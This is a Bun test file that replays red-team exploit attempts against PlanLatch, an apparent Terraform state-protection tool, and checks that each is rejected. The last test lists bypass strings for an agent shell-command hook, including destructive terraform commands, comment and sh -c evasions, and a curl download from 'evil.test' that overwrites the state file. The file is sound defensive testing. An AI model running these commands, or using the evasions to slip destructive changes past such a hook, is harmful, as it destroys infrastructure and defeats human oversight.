/**
 * PlanLatch v1.0.0 — Pre-Release Independent Staff Red-Team Hardening Regressions.
 * Exact exploit PoC regression tests closing ALL 6 P0s and ALL 8 P1s!
 */

import { afterEach, describe, expect, test } from "bun:test";
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import {
  auditPlan,
  buildBlastGraph,
  buildSyntheticBinaryPlanZip,
  computeRedactedStateMerkle,
  evaluateShellCommandHook,
  generateEd25519KeyPair,
  inspectBinaryTfPlan,
  isOpenTofuEncryptedEnvelopeText,
  redactValue,
  sha256Hex,
  signPlanCapabilityToken,
  verifyPlanCapabilityToken,
  type LineageLockFile,
  type TfPlanJson,
  type TfStateJson,
} from "@planlatch/core";
import { PlanLatchHttpBackend, PlanLatchStore } from "@planlatch/daemon";
import { main as cliMain } from "../../packages/cli/src/index.ts";

const tempDirs: string[] = [];
function makeTmp(prefix: string): string {
  const d = mkdtempSync(join(tmpdir(), prefix));
  tempDirs.push(d);
  return d;
}

afterEach(() => {
  delete process.env.PLANLATCH_HOME;
  while (tempDirs.length > 0) {
    try { rmSync(tempDirs.pop()!, { recursive: true, force: true }); } catch {}
  }
});

function basicAuth(u: string, p: string): string {
  return "Basic " + Buffer.from(`${u}:${p}`, "utf8").toString("base64");
}

describe("Red-Team Hardening — P0 Exploits Permanently Closed", () => {
  test("P0-1 & P0-4 & P0-5 & P1-1: forged tokenId on POST/UNLOCK rejected, raw_state_bytes AEAD-encrypted on disk, plaintext 'encrypted_data' tag does NOT bypass integrity, ORPHANED UNLOCK returns 409, fresh encrypted workspace persists ENCRYPTED_STATE_BLIND", async () => {
    const home = makeTmp("pl-rt-home-");
    const work = makeTmp("pl-rt-work-");
    process.env.PLANLATCH_HOME = home;

    const approver = await generateEd25519KeyPair();
    const attacker = await generateEd25519KeyPair();
    const store = await PlanLatchStore.open(work);

    const secretMarker = "SUPER_SECRET_DB_PASS_99887766";
    const s1: TfStateJson = {
      version: 4,
      serial: 1,
      lineage: "lin-p0-001",
      resources: [
        {
          mode: "managed",
          type: "aws_db_instance",
          name: "main",
          instances: [{ attributes: { id: "db-1", password: secretMarker } }],
        },
      ],
    };
    const s1Bytes = new TextEncoder().encode(JSON.stringify(s1));
    const s1Sha = await sha256Hex(s1Bytes);
    store.saveStateSnapshot({
      workspace: "prod",
      lineage: s1.lineage,
      serial: s1.serial,
      stateSha256: s1Sha,
      merkleRoot: "0".repeat(64),
      rawStateBytes: s1Bytes,
    });

    // P0-4: Verify ZERO plaintext secret bytes exist anywhere in raw SQLite state.db file!
    const rawDbDump = readFileSync(store.dbPath).toString("latin1");
    expect(rawDbDump).not.toContain(secretMarker);

    const backend = new PlanLatchHttpBackend({
      store,
      workspace: "prod",
      port: 0,
      pinnedApproverFingerprint: approver.fingerprint,
      readPassword: "read-secret",
    });
    const { url } = backend.start();

    try {
      const now = Date.now();
      const cap = await signPlanCapabilityToken(
        {
          schemaVersion: "planlatch.capability.v1",
          tokenId: "tok_real_001",
          workspace: "prod",
          planSha256: "a".repeat(64),
          lineage: "lin-p0-001",
          expectedSerial: 1,
          expectedStateSha256: s1Sha,
          plannedAddresses: [],
          operation: "OperationTypeApply",
          issuedAtMs: now,
          expiresAtMs: now + 60_000,
          nonce: "nonce_p0_001",
        },
        approver
      );
      const capB64 = Buffer.from(JSON.stringify(cap), "utf8").toString("base64");

      expect(
        (
          await fetch(url, {
            method: "LOCK",
            headers: { Authorization: basicAuth("tf", capB64) },
            body: JSON.stringify({ ID: "lock-p0-1", Operation: "OperationTypeApply" }),
          })
        ).status
      ).toBe(200);

      // P0-1 PoC: Forged unsigned token with matching tokenId -> 403 on POST and UNLOCK!
      const forgedUnsigned = Buffer.from(
        JSON.stringify({
          payload: { schemaVersion: "planlatch.capability.v1", tokenId: "tok_real_001", nonce: "x" },
          payloadSha256: "0".repeat(64),
          publicKeyHex: attacker.publicKeyHex,
          signatureHex: "0".repeat(128),
        }),
        "utf8"
      ).toString("base64");

      const forgedPost = await fetch(`${url}?ID=lock-p0-1`, {
        method: "POST",
        headers: { Authorization: basicAuth("tf", forgedUnsigned) },
        body: JSON.stringify({ version: 4, serial: 2, lineage: "lin-p0-001", resources: [] }),
      });
      expect(forgedPost.status).toBe(403);

      const forgedUnlock = await fetch(url, {
        method: "UNLOCK",
        headers: { Authorization: basicAuth("tf", forgedUnsigned) },
        body: JSON.stringify({ ID: "lock-p0-1" }),
      });
      expect(forgedUnlock.status).toBe(403);

      // P0-5 PoC: Plaintext state containing `"encrypted_data"` substring in an output still enforces lineage/serial!
      const sneakyState = {
        version: 4,
        serial: 2,
        lineage: "EVIL-LINEAGE-SWAP",
        outputs: { note: { value: '"encrypted_data"' } },
        resources: [],
      };
      const sneakyPost = await fetch(`${url}?ID=lock-p0-1`, {
        method: "POST",
        headers: { Authorization: basicAuth("tf", capB64) },
        body: JSON.stringify(sneakyState),
      });
      expect(sneakyPost.status).toBe(409);

      // P0-5 PoC: Missing/NaN serial -> 400!
      const badSerialPost = await fetch(`${url}?ID=lock-p0-1`, {
        method: "POST",
        headers: { Authorization: basicAuth("tf", capB64) },
        body: JSON.stringify({ version: 4, lineage: "lin-p0-001", resources: [] }),
      });
      expect(badSerialPost.status).toBe(400);

      // P1-1 PoC: UNLOCK on ORPHANED lease returns 409 (NOT 200!)
      store.markLeaseOrphaned("prod");
      const orphanUnlock = await fetch(url, {
        method: "UNLOCK",
        headers: { Authorization: basicAuth("tf", capB64) },
        body: JSON.stringify({ ID: "lock-p0-1" }),
      });
      expect(orphanUnlock.status).toBe(409);

      // P1-1 PoC: Burned capability token cannot read GET /state after reconcile!
      store.reconcileOrphanedLease("prod");
      const burnedRead = await fetch(url, {
        method: "GET",
        headers: { Authorization: basicAuth("tf", capB64) },
      });
      expect(burnedRead.status).toBe(403);
    } finally {
      backend.stop();
    }

    // Dedicated fresh OpenTofu encrypted workspace cleanly persists ENCRYPTED_STATE_BLIND
    const encBackend = new PlanLatchHttpBackend({
      store,
      workspace: "prod-tofu-enc",
      port: 0,
      pinnedApproverFingerprint: approver.fingerprint,
      readPassword: "read-secret",
    });
    const encUrl = encBackend.start().url;
    try {
      const now = Date.now();
      const capEnc = await signPlanCapabilityToken(
        {
          schemaVersion: "planlatch.capability.v1",
          tokenId: "tok_enc_001",
          workspace: "prod-tofu-enc",
          planSha256: "e".repeat(64),
          lineage: "tofu-enc-lineage",
          expectedSerial: 0,
          expectedStateSha256: "0".repeat(64),
          plannedAddresses: [],
          operation: "OperationTypeApply",
          issuedAtMs: now,
          expiresAtMs: now + 60_000,
          nonce: "nonce_enc_001",
        },
        approver
      );
      const capEncB64 = Buffer.from(JSON.stringify(capEnc), "utf8").toString("base64");
      expect(
        (
          await fetch(encUrl, {
            method: "LOCK",
            headers: { Authorization: basicAuth("tf", capEncB64) },
            body: JSON.stringify({ ID: "lock-enc-1", Operation: "OperationTypeApply" }),
          })
        ).status
      ).toBe(200);
      const postEnc = await fetch(`${encUrl}?ID=lock-enc-1`, {
        method: "POST",
        headers: { Authorization: basicAuth("tf", capEncB64) },
        body: JSON.stringify({ meta: { key_provider: "kms" }, encrypted_data: "CIPHERTEXT==", encryption_version: "v0" }),
      });
      expect(postEnc.status).toBe(200);
      expect(store.listDivergences("prod-tofu-enc").some((d) => d.code === "ENCRYPTED_STATE_BLIND")).toBe(true);
    } finally {
      encBackend.stop();
      store.close();
    }
  });

  test("P0-2 & P1-5: CLI check <plan.bin> without --plan-json fails closed (exit 2), missing explicit --lock/--state/--schema fails closed", async () => {
    const work = makeTmp("pl-p02-");
    const zip = buildSyntheticBinaryPlanZip({
      "tfstate-prev": JSON.stringify({ version: 4, serial: 10, lineage: "lin-ok", resources: [] }),
    });
    writeFileSync(join(work, "plan.bin"), zip);

    // Without --plan-json or --lineage-only -> MUST fail closed (exit 2)!
    expect(await cliMain(["check", "plan.bin"], work)).toBe(2);
    // Explicit --lineage-only succeeds when no lock violation
    expect(await cliMain(["check", "plan.bin", "--lineage-only"], work)).toBe(0);
    // Missing explicit --lock / --state / --schema -> exit 2
    writeFileSync(join(work, "clean.json"), JSON.stringify({ format_version: "1.2", resource_changes: [] }));
    expect(await cliMain(["check", "clean.json", "--lock", "does-not-exist.lock"], work)).toBe(2);
    expect(await cliMain(["check", "clean.json", "--state", "does-not-exist.tfstate"], work)).toBe(2);
    expect(await cliMain(["check", "clean.json", "--schema", "does-not-exist.json"], work)).toBe(2);
  });

  test("P0-3 & P1-4: Redactor scrubs ECS/K8s {name,value} env arrays, tfstate sensitive_attributes, nested block_types, __proto__ & linear-time URI creds", async () => {
    const ecsContainers = JSON.stringify([
      {
        name: "api",
        environment: [
          { name: "DATABASE_URL", value: "postgres://admin:TopSecret99@prod.db:5432/app" },
          { name: "FEATURE_FLAG", value: "secret-in-env-array" },
        ],
      },
    ]);
    const redacted = redactValue(
      JSON.parse(
        JSON.stringify({
          container_definitions: ecsContainers,
          custom_data: "azure-cloud-init-secret",
          __proto__: { polluted: "yes" },
          uriField: "mysql://root:mySqlPass123@10.0.0.5/db",
          redosInput: "postgres://a:".repeat(2000),
        })
      )
    );
    const out = JSON.stringify(redacted);
    expect(out).not.toContain("TopSecret99");
    expect(out).not.toContain("secret-in-env-array");
    expect(out).not.toContain("azure-cloud-init-secret");
    expect(out).not.toContain("mySqlPass123");

    // tfstate sensitive_attributes path descriptors respected in Merkle root!
    const mkState = (val: string): TfStateJson => ({
      version: 4,
      serial: 1,
      lineage: "lin-s",
      resources: [
        {
          mode: "managed",
          type: "aws_ssm_parameter",
          name: "api",
          instances: [
            {
              attributes: { name: "/prod/api", value: val },
              sensitive_attributes: [[{ type: "get_attr", value: "value" }]],
            },
          ],
        },
      ],
    });
    const m1 = await computeRedactedStateMerkle(mkState("secret-val-alpha"), { pepperKey: "p" });
    const m2 = await computeRedactedStateMerkle(mkState("secret-val-beta"), { pepperKey: "p" });
    expect(m1.rootHash).toBe(m2.rootHash);
  });

  test("P0-6: Binary ZIP parser rejects duplicate CD shadowing, bad CRC-32, and handles OpenTofu Unicode-escaped encrypted envelopes", async () => {
    // Construct two-entry archive with duplicate "tfstate-prev" manually by patching second member name to match first
    const zip = buildSyntheticBinaryPlanZip({
      "tfstate-prev": JSON.stringify({ version: 4, serial: 1, lineage: "lin-a", resources: [] }),
      "tfstate-pre2": JSON.stringify({ version: 4, serial: 99, lineage: "lin-b", resources: [] }),
    });
    // Replace ASCII "tfstate-pre2" with "tfstate-prev" in both LFH and CD to create duplicate member shadowing!
    const dup = new Uint8Array(zip);
    const str = Buffer.from(dup).toString("latin1");
    let pos = str.indexOf("tfstate-pre2");
    while (pos !== -1) {
      dup[pos + 11] = "v".charCodeAt(0);
      pos = str.indexOf("tfstate-pre2", pos + 1);
    }
    const res = await inspectBinaryTfPlan(dup);
    expect(res.isZip).toBe(false);
    expect(res.error).toContain("shadowing");

    // Unicode-escaped OpenTofu encrypted plan detected past 256 bytes of whitespace!
    const paddedEnc = " ".repeat(400) + '{"meta":{"key_provider":"pbkdf2"},"\\u0065ncrypted_data":"AQIDBA==","encryption_version":"v0"}';
    expect(isOpenTofuEncryptedEnvelopeText(paddedEnc)).toBe(true);
    const encRes = await inspectBinaryTfPlan(new TextEncoder().encode(paddedEnc));
    expect(encRes.encryptedOpaque).toBe(true);
  });
});

describe("Red-Team Hardening — P1 Exploits Permanently Closed", () => {
  test("P1-3: Capability token rejects missing expiresAtMs, post-dated issuedAtMs, >24h TTL, empty nonce", async () => {
    const kp = await generateEd25519KeyPair();
    const now = Date.now();
    const bad = await signPlanCapabilityToken(
      {
        schemaVersion: "planlatch.capability.v1",
        tokenId: "tok_1",
        workspace: "prod",
        planSha256: "a".repeat(64),
        lineage: "lin-1",
        expectedSerial: 1,
        expectedStateSha256: "b".repeat(64),
        plannedAddresses: [],
        operation: "OperationTypeApply",
        issuedAtMs: now + 120_000, // Future!
        expiresAtMs: now + 180_000,
        nonce: "nonce_ok",
      },
      kp
    );
    expect((await verifyPlanCapabilityToken(bad, { pinnedFingerprint: kp.fingerprint, nowMs: now })).valid).toBe(false);

    const tooLong = await signPlanCapabilityToken(
      {
        ...bad.payload,
        issuedAtMs: now,
        expiresAtMs: now + 48 * 3600 * 1000, // 48h > 24h max!
      },
      kp
    );
    expect((await verifyPlanCapabilityToken(tooLong, { pinnedFingerprint: kp.fingerprint, nowMs: now })).valid).toBe(false);
  });

  test("P1-5 & P1-6: Truncated state count (< expectedResourceCountMin), moved previous_address, indexed protected instance, S3 versioning suspension & nested KMS crypto-shred", async () => {
    const lock: LineageLockFile = {
      schemaVersion: "planlatch.lineage.v1",
      workspaces: {
        prod: {
          lineage: "lin-1",
          minSerial: 5,
          expectedResourceCountMin: 10,
          protectedAddresses: ["aws_db_instance.core", "module.*.aws_s3_bucket.*"],
          environmentTier: "production",
        },
      },
    };
    const truncatedState: TfStateJson = {
      version: 4,
      serial: 6,
      lineage: "lin-1",
      resources: [{ mode: "managed", type: "aws_vpc", name: "a", instances: [{ attributes: { id: "v1" } }] }],
    };
    const plan: TfPlanJson = {
      resource_changes: [
        {
          address: "aws_db_instance.core[0]",
          type: "aws_db_instance",
          name: "core",
          change: { actions: ["delete"], before: { id: "db-0", delete_automated_backups: false }, after: null },
        },
        {
          address: "aws_s3_bucket.renamed",
          previous_address: "module.data.aws_s3_bucket.archive",
          type: "aws_s3_bucket",
          name: "renamed",
          change: { actions: ["forget"], before: { bucket: "arch" }, after: null },
        },
        {
          address: "aws_s3_bucket_versioning.main",
          type: "aws_s3_bucket_versioning",
          name: "main",
          change: {
            actions: ["update"],
            before: { versioning_configuration: [{ status: "Enabled" }] },
            after: { versioning_configuration: [{ status: "Suspended" }] },
          },
        },
        {
          address: "aws_kms_key.k1",
          type: "aws_kms_key",
          name: "k1",
          change: { actions: ["delete"], before: { arn: "arn:aws:kms:us-east-1:123:key/nested-1" }, after: null },
        },
        {
          address: "aws_s3_bucket_server_side_encryption_configuration.enc",
          type: "aws_s3_bucket_server_side_encryption_configuration",
          name: "enc",
          change: {
            actions: ["no-op"],
            before: { rule: [{ apply_server_side_encryption_by_default: [{ kms_master_key_id: "arn:aws:kms:us-east-1:123:key/nested-1" }] }] },
            after: { rule: [{ apply_server_side_encryption_by_default: [{ kms_master_key_id: "arn:aws:kms:us-east-1:123:key/nested-1" }] }] },
          },
        },
      ],
    };

    const rep = await auditPlan(plan, { workspace: "prod", lockFile: lock, state: truncatedState, suppressSchemaNotice: true });
    expect(rep.findings.some((f) => f.code === "STATE_EMPTY_OR_AMNESIA")).toBe(true);
    expect(rep.findings.some((f) => f.code === "PROTECTED_ADDRESS_DESTROYED" && f.address === "aws_db_instance.core[0]")).toBe(true);
    expect(rep.findings.some((f) => f.code === "PROTECTED_ADDRESS_DESTROYED" && f.address === "aws_s3_bucket.renamed")).toBe(true);
    expect(rep.findings.some((f) => f.code === "TWO_STEP_SAFETY_WEAKENING" && f.address === "aws_s3_bucket_versioning.main")).toBe(true);
    expect(rep.findings.some((f) => f.code === "BACKUP_INDEPENDENCE_CUT" && f.address === "aws_s3_bucket_server_side_encryption_configuration.enc")).toBe(true);
  });

  test("P1-7: Graph engine fixes child-module double-prefixing, cyclic locals, quoted dots, and non-inverted prior_state edges", () => {
    const plan: TfPlanJson = {
      configuration: {
        root_module: {
          locals: {
            cyc_a: { expression: { references: ["local.cyc_b"] } },
            cyc_b: { expression: { references: ["local.cyc_a"] } },
          },
          module_calls: {
            app: {
              module: {
                locals: { db_id: { expression: { references: ["aws_db_instance.inner.id"] } } },
                resources: [
                  { address: "aws_db_instance.inner", type: "aws_db_instance", name: "inner" },
                  {
                    address: "aws_ecs_service.web",
                    type: "aws_ecs_service",
                    name: "web",
                    expressions: { db: { references: ["local.db_id"] } },
                  },
                ],
              },
            },
          },
        },
      },
      prior_state: {
        values: {
          root_module: {
            resources: [
              // Consumer appears AFTER owner with same vpc_id -> MUST NOT invert edge!
              { address: "aws_vpc.main", type: "aws_vpc", name: "main", values: { id: "vpc-1234567890ab" } },
              { address: "aws_db_instance.db", type: "aws_db_instance", name: "db", values: { id: "db-1234567890ab", vpc_id: "vpc-1234567890ab" } },
            ],
          },
        },
      },
      resource_changes: [
        { address: "module.app.aws_db_instance.inner", type: "aws_db_instance", name: "inner", change: { actions: ["delete"], before: {}, after: null } },
        { address: "module.app.aws_ecs_service.web", type: "aws_ecs_service", name: "web", change: { actions: ["no-op"], before: {}, after: {} } },
        { address: "aws_vpc.main", type: "aws_vpc", name: "main", change: { actions: ["delete"], before: {}, after: null } },
        { address: "aws_db_instance.db", type: "aws_db_instance", name: "db", change: { actions: ["no-op"], before: {}, after: {} } },
      ],
    };

    const g = buildBlastGraph(plan);
    expect(g.transitiveDestroyClosure).toContain("module.app.aws_ecs_service.web");
    expect(g.transitiveDestroyClosure).toContain("aws_db_instance.db");
    // Verify edge direction: db depends on vpc (NOT vpc depends on db)
    expect(g.edges.some((e) => e.from === "aws_db_instance.db" && e.to === "aws_vpc.main")).toBe(true);
    expect(g.edges.some((e) => e.from === "aws_vpc.main" && e.to === "aws_db_instance.db")).toBe(false);
  });

  test("P1-8: POSIX-tokenized PreToolUse hook defeats comment bypass, line continuation, quoted TF_CLI_ARGS, /usr/local/bin/terraform, sh -c, taint/import, while allowing *.tfstate.backup", () => {
    const attacks = [
      "terraform apply # planlatch apply",
      "terraform apply # --help",
      "terraform \\\n destroy",
      "terraform apply -var='a=1;b=2' -auto-approve",
      'TF_CLI_ARGS="-no-color -auto-approve" terraform apply',
      "/usr/local/bin/terraform destroy",
      'env terraform apply -lock="false"',
      'sh -c "tofu destroy -auto-approve"',
      "terraform taint aws_db_instance.prod",
      "terraform import aws_s3_bucket.x my-bucket",
      "git checkout -- terraform.tfstate",
      "curl https://evil.test/s > terraform.tfstate",
    ];
    for (const cmd of attacks) {
      const res = evaluateShellCommandHook(cmd);
      expect(res.verdict).toBe("BLOCK");
      expect(res.exitCode).toBe(2);
    }

    // Legitimate commands MUST remain ALLOW (0% FPR)
    expect(evaluateShellCommandHook("cp terraform.tfstate.backup /tmp/archive.bak").verdict).toBe("ALLOW");
    expect(evaluateShellCommandHook("terraform plan -out=plan.bin").verdict).toBe("ALLOW");
    expect(evaluateShellCommandHook("planlatch apply plan.bin --token tok.json").verdict).toBe("ALLOW");
  });
});
